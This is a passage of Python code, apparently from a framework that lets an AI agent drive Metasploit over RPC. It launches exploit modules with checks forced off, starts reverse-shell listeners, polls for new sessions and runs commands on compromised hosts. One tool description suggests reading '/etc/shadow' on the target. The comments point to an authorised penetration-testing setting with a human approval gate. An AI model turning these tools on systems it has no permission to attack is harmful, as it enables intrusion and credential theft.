            # is inconclusive (ForceExploit=true).  The operator has already
            # approved this run via the human-in-the-loop gate, so the check
            # is pure friction — and for backdoor-style exploits it actively
            # misfires: once the backdoor port (e.g. 6200) is open from a
            # prior run, AutoCheck aborts with "Cannot reliably check
            # exploitability … set ForceExploit true".  Both options are
            # settable datastore options and the caller can override either
            # by passing it in `options` (the loop above already applied it).
            if mtype == "exploit":
                if "AutoCheck" in module.options and "AutoCheck" not in opts:
                    module["AutoCheck"] = False
                if "ForceExploit" in module.options and "ForceExploit" not in opts:
                    module["ForceExploit"] = True

            # Load payload_mod only when start_handler needs default LHOST/LPORT
            # (or to coerce payload-level options when already fetched); we no
            # longer call module.execute(payload=payload_mod) because of
            # pymetasploit3's DisablePayloadHandler/AutoLoadExtensions bugs.
            payload_mod = None
            handler_job = None
            resolved_handler_opts: dict[str, Any] = {}
            if start_handler:
                if not payload_name:
                    return (
                        "start_handler=True requires a PAYLOAD in options (a "
                        "reverse/bind payload), but none was provided. Either "
                        "set PAYLOAD/LHOST/LPORT and retry, or set "
                        "start_handler=False if this module needs no listener."
                    )
                lhost = opts.get("LHOST")
                lport = opts.get("LPORT")
                if not lhost or not lport:
                    payload_mod = await asyncio.to_thread(
                        self.client.modules.use, "payload", payload_name
                    )
                    if not lhost and "LHOST" in payload_mod.options:
                        lhost = payload_mod["LHOST"]
                    if not lport and "LPORT" in payload_mod.options:
                        lport = payload_mod["LPORT"]
                if not lhost or not lport:
                    return (
                        "start_handler=True requires LHOST and LPORT in options "
                        f"(got LHOST={lhost!r}, LPORT={lport!r}). LHOST must be an "
                        "IP the TARGET can route a connection back to. Set "
                        "PAYLOAD, LHOST, LPORT and retry."
                    )
                resolved_handler_opts["LHOST"] = lhost
                resolved_handler_opts["LPORT"] = lport
                if isinstance(lport, str):
                    try:
                        resolved_handler_opts["LPORT"] = int(lport)
                    except ValueError:
                        pass
                handler_job, _handler_err = await self._start_handler_job(
                    payload_name, lhost, resolved_handler_opts["LPORT"]
                )
                if handler_job is None:
                    return _handler_err

                if mtype == "exploit" and "DisablePayloadHandler" in module.options:
                    module["DisablePayloadHandler"] = True

            from pymetasploit3.msfrpc import MsfRpcMethod

            if mtype == "exploit" and payload_name:
                runopts = dict(module.runoptions)
                runopts["PAYLOAD"] = payload_name
                runopts["TARGET"] = module.target
                # Forward resolved handler defaults when opts omitted them.
                for k, v in resolved_handler_opts.items():
                    if k not in module.options and k not in opts:
                        runopts[k] = v
                for opt_name, opt_val in opts.items():
                    if opt_name not in module.options:
                        coerced_val = _coerce_option(opt_name, opt_val, payload_mod)
                        if opt_name == "LPORT" and isinstance(coerced_val, str):
                            try:
                                coerced_val = int(coerced_val)
                            except ValueError:
                                pass
                        if isinstance(coerced_val, (str, int, float, bool)):
                            runopts[opt_name] = coerced_val
                result = await asyncio.to_thread(
                    self.client.call,
                    MsfRpcMethod.ModuleExecute,
                    [mtype, mname, runopts],
                )
            else:
                result = await asyncio.to_thread(module.execute)

            # module.execute() normally returns {'job_id': <int>, 'uuid': <str>}
            # from the MSF RPC 'module.execute' endpoint.  Three failure shapes
            # must be detected here and surfaced as a clear error instead of
            # being masked by the 30s session-poll below:
            #
            #   1. MSF refuses to launch (no/invalid PAYLOAD, missing required
            #      option, or DisablePayloadHandler on a module that needs its
            #      own handler):  {'job_id': None, 'uuid': None}.
            #   2. MSF rejects the option set outright (e.g. pymetasploit3
            #      serializing a meterpreter payload's AutoLoadExtensions as a
            #      non-scalar):  {'error': true, 'error_message': '...',
            #      'error_string': '...', 'error_code': 400}.
            #   3. Older pymetasploit3 that omits the key entirely, so the
            #      '.get(..., "?")' placeholder "?" slips through the None
            #      check below.
            launch_error_msg = None
            if isinstance(result, dict) and result.get("error"):
                launch_error_msg = (
                    result.get("error_message")
                    or result.get("error_string")
                    or str(result)
                )
                job_id = None
                run_uuid = result.get("uuid")
            elif isinstance(result, dict):
                job_id = result.get("job_id", result.get("jobID"))
                run_uuid = result.get("uuid")
            else:
                # Older MSF/pymetasploit3 may return a bare job id.
                job_id = result
                run_uuid = None

            # job_id is "missing" when it is None, or the "?" placeholder
            # (older client that returned no job_id/jobID key), or an empty
            # string.  Treat all of these as "MSF refused to launch".
            job_missing = (
                job_id is None
                or (isinstance(job_id, str) and not job_id.strip())
            )

            if launch_error_msg is not None or job_missing:
                # We may have started a separate handler expecting this module
                # to launch handler-less; if the module refused to launch
                # (e.g. a "manual" exploit like vsftpd_234_backdoor that REQUIRES
                # its own handler and rejects DisablePayloadHandler), stop the
                # handler we started so it isn't left orphaned on LHOST:LPORT.
                if handler_job is not None:
                    try:
                        await asyncio.to_thread(self.client.jobs.stop, str(handler_job))
                    except Exception:
                        logger.debug(
                            "swallowed exception stopping orphan handler job %s",
                            handler_job, exc_info=True,
                        )
                hint = ""
                if mtype == "exploit":
                    if not payload_name:
                        hint = (
                            " For an exploit module this usually means no PAYLOAD "
                            "was supplied — MSF needs a payload (and LHOST/LPORT for "
                            "reverse/bind payloads) to launch. Add PAYLOAD, LHOST, "
                            "LPORT to options and set start_handler=True."
                        )
                    elif start_handler:
                        hint = (
                            " A PAYLOAD was supplied and start_handler=True disabled "
                            "the module's own handler (DisablePayloadHandler), but MSF "
                            "refused to launch. Some 'manual' exploits (e.g. "
                            "vsftpd_234_backdoor) REQUIRE their own handler and reject "
                            "DisablePayloadHandler. Retry with start_handler=False and a "
                            "LHOST the TARGET can route a connection back to."
                        )
                    else:
                        hint = (
                            " A PAYLOAD was supplied but MSF still refused to launch "
                            "— verify the payload is compatible with this module/"
                            "target and that all required options (RHOSTS, etc.) are "
                            "set and correctly typed."
                        )
                if launch_error_msg is not None:
                    return (
                        f"MSF rejected the launch of '{module_path}': "
                        f"{launch_error_msg}. The module never ran, so no session "
                        f"can be created.{hint}"
                    )
                return (
                    f"MSF refused to launch module '{module_path}' (job_id=null, "
                    f"uuid={run_uuid}). The module never ran, so no session can be "
                    f"created.{hint}"
                )

            # Poll for new sessions.  ssh_login and similar auxiliaries take
            # a few seconds to connect and create a session; without this
            # loop the tool returns before the session exists.
            #
            # We also track TRANSIENT sessions — session IDs that appeared
            # briefly and then vanished before the next poll.  This happens
            # when a session is created but dies almost immediately (staged
            # payload staging failure, AV killing the payload process, etc.).
            # Without this tracking, the loop would simply never see the
            # session and report "No new sessions detected", hiding the real
            # failure from the caller.
            #
            # In the same loop we poll 'module.results' by uuid so we can
            # surface the module's own output (login results, scan findings,
            # check codes, run errors) as soon as the run finishes.  For
            # exploit handler jobs that stay alive (ExitOnSession=false) the
            # status never leaves "running", so those rely on the session
            # signal; scanners/ssh_login reach "completed" quickly and we
            # break as soon as they do.
            new_sessions = []
            transient_sessions = set()
            seen_once = set()  # session IDs we observed at least once
            module_result = None  # parsed module.results payload when finished
            deadline = _time.time() + MSF_SESSION_POLL_SECONDS
            while _time.time() < deadline:
                await asyncio.sleep(MSF_SESSION_POLL_INTERVAL)
                after = set((await asyncio.to_thread(lambda: self.client.sessions.list)).keys())
                current_new = after - before
                # Detect sessions that appeared since the last poll but are
                # already gone — they were transient.
                gone = seen_once - after
                transient_sessions |= gone
                seen_once |= current_new
                new_sessions = sorted(current_new, key=_session_sort_key)

                if run_uuid is not None and module_result is None:
                    try:
                        mr = await asyncio.to_thread(
                            self.client.jobs.info_by_uuid, run_uuid
                        )
                    except Exception:
                        logger.debug(
                            "jobs.info_by_uuid(%s) failed", run_uuid, exc_info=True
                        )
                        mr = None
                    if isinstance(mr, dict) and "status" in mr:
                        if mr["status"] in ("completed", "errored"):
                            module_result = mr

                if new_sessions or module_result is not None:
                    break

            # Render the module's own output (the "good info" that used to be
            # dropped).  Keep it bounded so a huge scan result doesn't blow
            # up the model's context window.
            results_blurb = ""
            if module_result is not None:
                status = module_result.get("status")
                if status == "errored":
                    results_blurb = (
                        "\nModule run errored: "
                        f"{module_result.get('error', '?')}"
                    )
                else:
                    rendered = _render_module_result(module_result.get("result"))
                    if rendered:
                        results_blurb = "\nModule output:\n" + rendered

            # Build a readable summary of any new sessions.  Emit TYPED
            # handles (Layer 1) so the caller cannot confuse an MSF numeric
            # session id with a paramiko "sess-NNNN" id — both are plausible-
            # looking arguments to the wrong tool.  The "msf:" prefix ties
            # the id to interact_session/close_msf_session unambiguously.
            session_summaries = []
            all_sessions = await asyncio.to_thread(lambda: self.client.sessions.list)
            for sid in new_sessions:
                info = all_sessions.get(sid, {})
                handle = format_handle("msf", str(sid))
                session_summaries.append(
                    f"  {handle}: type={info.get('type', '?')} "
                    f"target={info.get('target_host', '?')} "
                    f"desc={info.get('desc', '?')}"
                )

            if session_summaries:
                msg = (
                    f"Module {module_path} executed (job_id={job_id}). "
                    f"{len(new_sessions)} new session(s) created:\n"
                    + "\n".join(session_summaries)
                    + "\nUse interact_session with the msf: handle(s) above to run commands."
                )
                if transient_sessions:
                    msg += (
                        f"\n\n[!] WARNING: {len(transient_sessions)} additional "
                        f"session(s) were created but died immediately (IDs: "
                        f"{sorted(transient_sessions, key=_session_sort_key)}). This usually "
                        "means the staged payload's handler exited before the "
                        "stage transfer completed (ExitOnSession was true), or "
                        "the payload process was killed on the target (AV/EDR)."
                    )
                return msg + results_blurb
            elif transient_sessions:
                return (
                    f"Module {module_path} executed (job_id={job_id}). "
                    f"{len(transient_sessions)} session(s) were created but "
                    f"closed immediately (IDs: {sorted(transient_sessions, key=_session_sort_key)}). "
                    "The payload likely connected back but the session died "
                    "before stabilizing. Common causes:\n"
                    "  - Handler exited before staging completed (ExitOnSession)\n"
                    "  - AV/EDR killed the payload process on the target\n"
                    "  - Architecture/platform mismatch in the payload\n"
                    "  - Network instability dropping the reverse connection\n"
                    "Check the msfconsole log for details. Consider a stageless "
                    "payload or verify the payload architecture matches the target."
                    + results_blurb
                )
            else:
                return (
                    f"Module {module_path} executed (job_id={job_id}). "
                    f"No new sessions detected within {MSF_SESSION_POLL_SECONDS:.0f}s. "
                    "The module may still be running; call list_sessions to check later."
                    + results_blurb
                )
        except Exception as e:
            logger.debug("swallowed exception in _execute_module_impl", exc_info=True)
            return {"status": "Failed", "error": f"MSF module execution error: {e}"}

    @framework_tool(
        "Validate options for a Metasploit payload (e.g. cmd/unix/reverse, "
        "windows/meterpreter/reverse_tcp) and list its available options. "
        "MSF RPC has no persistent global 'set PAYLOAD' state — pass the "
        "payload name and options directly inside dispatch_metasploit(options=...) "
        "when executing an exploit."
    )
    async def set_payload(self, payload_name: str, options: dict[str, Any]):
        """
        Validate payload options against a Metasploit payload module.

        In the RPC model there is no global console 'set PAYLOAD' state, so
        this call does not persist options for subsequent dispatches; pass
        ``PAYLOAD`` and its options directly to ``dispatch_metasploit``.
        """
        if not await self._ensure_running():
            return {"status": "Failed", "error": "MSF RPC is not running."}

        try:
            module = await asyncio.to_thread(
                self.client.modules.use, "payload", payload_name
            )
            applied = {}
            for option, value in (options or {}).items():
                coerced = _coerce_option(option, value, module)
                module[option] = coerced
                applied[option] = coerced
            return (
                f"Payload '{payload_name}' options validated: {applied}\n"
                "NOTE: MSF RPC is stateless — these options are NOT saved globally. "
                "Pass PAYLOAD and these options inside dispatch_metasploit(..., options={...}).\n"
                f"Available options: {module.options}"
            )
        except Exception as e:
            logger.debug("swallowed exception in set_payload", exc_info=True)
            return {"status": "Failed", "error": f"MSF set_payload error: {e}"}

    @framework_tool(
        "Show the available options and required parameters for a specific "
        "Metasploit module (e.g. RHOSTS, USERNAME, PAYLOAD, LHOST). Use this "
        "before executing a module to see what needs to be set."
    )
    async def get_options(self, module_path: str):
        """
        Retrieve the options for a given Metasploit module.
        """
        if not await self._ensure_running():
            return {"status": "Failed", "error": "MSF RPC is not running."}

        try:
            # pymetasploit3 ModuleManager has use(mtype, mname), not load().
            parts = module_path.split("/", 1)
            if len(parts) != 2:
                return f"Invalid module_path '{module_path}'. Expected 'type/name', e.g. 'auxiliary/scanner/ssh/ssh_login'."
            mtype, mname = parts[0], parts[1]
            module = await asyncio.to_thread(self.client.modules.use, mtype, mname)
            options = await asyncio.to_thread(lambda: module.options)
            return str(options)
        except Exception as e:
            logger.debug("swallowed exception in get_options", exc_info=True)
            return {"status": "Failed", "error": f"MSF get_options error: {e}"}

    @framework_tool(
        "Run a command on an active Metasploit session (shell or meterpreter). "
        "Use this after dispatch_metasploit creates a session to run commands like "
        "'id', 'whoami', 'cat /etc/shadow' on the compromised target. Pass the "
        "'msf:' handle returned by dispatch_metasploit (e.g. 'msf:1'). The session "
        "stays alive for follow-up commands.",
        accepted_handle_kinds=["msf"],
        untrusted_target=True,
    )
    async def interact_session(self, handle: str, command: str):
        """
        Send a command to a specific active Metasploit session and read the
        response.  Works with both shell and meterpreter sessions.

        The session stays alive in MSF after this call returns, so you can
        call interact_session again with the same handle for follow-up
        commands.

        For shell sessions, a unique per-command exit-code sentinel is
        appended so echoed input cannot prematurely terminate draining and
        commands with no stdout still report success/failure cleanly.

        Args:
            handle: The 'msf:' handle returned by dispatch_metasploit (e.g. 'msf:1').
            command: The command to execute within the session.
        """
        if not await self._ensure_running():
            return {"status": "Failed", "error": "MSF RPC is not running."}

        try:
            kind, sid = parse_handle(handle)
            if kind != "msf":
                return {
                    "status": "Failed",
                    "error": (
                        f"Handle {handle!r} is a {kind!r} session, not an 'msf' "
                        "session — pass an 'msf:<id>' handle from list_sessions."
                    ),
                }
            sessions = await asyncio.to_thread(lambda: self.client.sessions.list)
            if sid not in sessions:
                return f"MSF session {handle} not found. Call list_sessions to see active sessions."

            session = await asyncio.to_thread(self.client.sessions.session, sid)
            session_info = sessions[sid]
            session_type = session_info.get("type", "")

            if "shell" in session_type:
                # Unique per-command sentinel prevents matching stale output
                # or the shell echoing the command itself ("echo <tok>_$?_").
                sentinel = f"__CMD_EXIT_{secrets.token_hex(4)}__"
                if _is_windows_session(session_info):
                    full_cmd = f"{command} & echo {sentinel}_%ERRORLEVEL%_"
                else:
                    full_cmd = f"{command}; echo {sentinel}_$?_"
                sentinel_re = re.compile(rf"{re.escape(sentinel)}_(-?\d+)_")

                await asyncio.to_thread(session.write, full_cmd)
                await asyncio.sleep(MSF_INTERACT_INITIAL_WAIT)

                output = ""
                deadline = _time.monotonic() + MSF_INTERACT_MAX_WAIT
                while True:
                    chunk = await asyncio.to_thread(session.read)
                    if isinstance(chunk, bytes):
                        chunk = chunk.decode("utf-8", errors="replace")
                    if chunk:
                        output += chunk
                    m = sentinel_re.search(output)
                    if m or _time.monotonic() >= deadline:
                        break
                    await asyncio.sleep(MSF_INTERACT_POLL_INTERVAL)

                exit_code = None
                clean_output = output
                if m:
                    exit_code = int(m.group(1))
                    clean_output = output[:m.start()].strip()

                # Strip the echoed command line even when the sentinel didn't match.
                if full_cmd in clean_output:
                    clean_output = clean_output.replace(full_cmd, "").strip()
                # Strip leading prompt artifacts.
                for prompt_char in ("$", "#", ">"):
                    if clean_output.startswith(prompt_char):
                        clean_output = clean_output[1:].lstrip()

                if exit_code is not None and exit_code == 0:
                    if clean_output:
                        return f"[SUCCESS exit=0] {clean_output}"
                    return "[SUCCESS exit=0] Command completed with no stdout output (normal for touch/mkdir/cp/etc)."
                elif exit_code is not None:
                    return f"[FAILED exit={exit_code}] {clean_output or '(no stdout)'}"
                else:
                    return f"[UNKNOWN] Raw output: {clean_output!r}"
            else:
                await asyncio.to_thread(session.write, command)
                await asyncio.sleep(MSF_INTERACT_INITIAL_WAIT)

                output = await asyncio.to_thread(session.read)
                if isinstance(output, bytes):
                    output = output.decode("utf-8", errors="replace")

                if not output or not output.strip():
                    await asyncio.sleep(MSF_INTERACT_INITIAL_WAIT)
                    output = await asyncio.to_thread(session.read)
                    if isinstance(output, bytes):
                        output = output.decode("utf-8", errors="replace")

                if output and output.strip():
                    return f"[OUTPUT] {output.strip()}"
                return f"[NO OUTPUT] Command sent to meterpreter session {handle}; no stdout returned (may be normal for this command type)."
        except Exception as e:
            logger.debug("swallowed exception in interact_session(%s)", handle, exc_info=True)
            return f"MSF session interaction error: {e}"

    @framework_tool(
        "Close and kill a specific Metasploit session. Pass the 'msf:' handle "
        "returned by dispatch_metasploit. Use this to clean up after exploitation "
        "when the session is no longer needed.",
        accepted_handle_kinds=["msf"],
    )
    async def close_msf_session(self, handle: str):
        """
        Kill and remove a Metasploit session.

        Args:
            handle: The 'msf:' handle of the MSF session to close (e.g. 'msf:1').
        """
        if not await self._ensure_running():
            return {"status": "Failed", "error": "MSF RPC is not running."}

        try:
            kind, sid = parse_handle(handle)
            if kind != "msf":
                return {
                    "status": "Failed",
                    "error": (
                        f"Handle {handle!r} is a {kind!r} session, not an 'msf' "
                        "session — pass an 'msf:<id>' handle from list_sessions."
                    ),
                }
            sessions = await asyncio.to_thread(lambda: self.client.sessions.list)
            if sid not in sessions:
                return f"MSF session {handle} not found."

            session = await asyncio.to_thread(self.client.sessions.session, sid)
            await asyncio.to_thread(session.stop)
            return f"MSF session {handle} closed."
        except Exception as e:
            logger.debug("swallowed exception in close_msf_session(%s)", handle, exc_info=True)
            return f"MSF session close error: {e}"
